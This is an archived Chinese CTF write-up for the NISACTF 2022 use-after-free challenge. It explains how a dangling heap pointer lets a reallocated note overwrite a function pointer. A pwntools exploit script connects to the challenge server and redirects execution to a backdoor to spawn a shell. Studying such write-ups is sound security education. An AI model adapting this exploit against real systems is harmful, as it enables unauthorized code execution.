---
title: PWN入门-UAF
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/10/PWN%E5%85%A5%E9%97%A8-UAF
published_at: '2024-03-10'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-UAF[NISACTF 2022]UAFUAF（Use After Free）。当堆上的一块空间被释放后没有赋值为NULL时，下一次分配还会分配到这一块堆，且数据依然保留。 思路如下： 利用create创建“note
  0”，并malloc给.bss段上的page。*(_DWORD *)page处为字符串地址...
license: 版权归原作者所有
content_hash: sha256:bbdb3fc8859d5b30932d1a2b13a870627a725c8fd086611a05ffd219277789cf
---

> **原文标题**：PWN入门-UAF
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/10/PWN%E5%85%A5%E9%97%A8-UAF>
> **发布日期**：2024-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [NISACTF 2022]UAF

UAF（Use After Free）。当堆上的一块空间被释放后没有赋值为`NULL`时，下一次分配还会分配到这一块堆，且数据依然保留。

思路如下：

利用`create`创建“note 0”，并`malloc`给.bss段上的page。`*(_DWORD *)page`处为字符串地址，`*((_DWORD *)page+1)`处为函数指针。

利用`del`将`page[0]`给`free`掉，但并未赋值为`NULL`。道理类似于栈，堆顶下移但`free`掉的数据仍然保留。

漏洞点在`show`中，但不接受参数0，所以要将序号推到1再进行shellcode写入。

再次`create`“note 1”，并`edit`时注入shellcode，这时。在+0偏移处写入4字节（i386架构）“sh\x00\x00”，偏移+4处写入后门`NICO`地址。

最后`show`“note 0”时,`page[0]`依然指向`create`“note 1”时分配的堆，并在`(*((void (__cdecl **)(char *))page + 1))(page);`处执行shellcode。

```python
from pwn import *
context(log_level='debug',arch='i386',os='linux')
p=remote("node4.anna.nssctf.cn",28763)
elf=ELF("./attachment")
p.recvuntil("4.show\n:")
p.sendline(b'1')
p.recvuntil("4.show\n:")
p.sendline(b'3')
p.recvuntil("Input page")
p.sendline(b'0')
p.recvuntil("4.show\n:")
p.sendline(b'1')
p.recvuntil("4.show\n:")
p.sendline(b'2')
p.recvuntil("Input page")
p.sendline(b'1')
p.recvuntil("Input your strings")
shellcode=b'sh\x00\x00'
nico_addr=elf.symbols["NICO"]
payload1=flat([shellcode,nico_addr])
p.sendline(payload1)
p.recvuntil("4.show\n:")
p.sendline(b'4')
p.recvuntil("Input page")
p.sendline(b'0')
p.interactive()
```
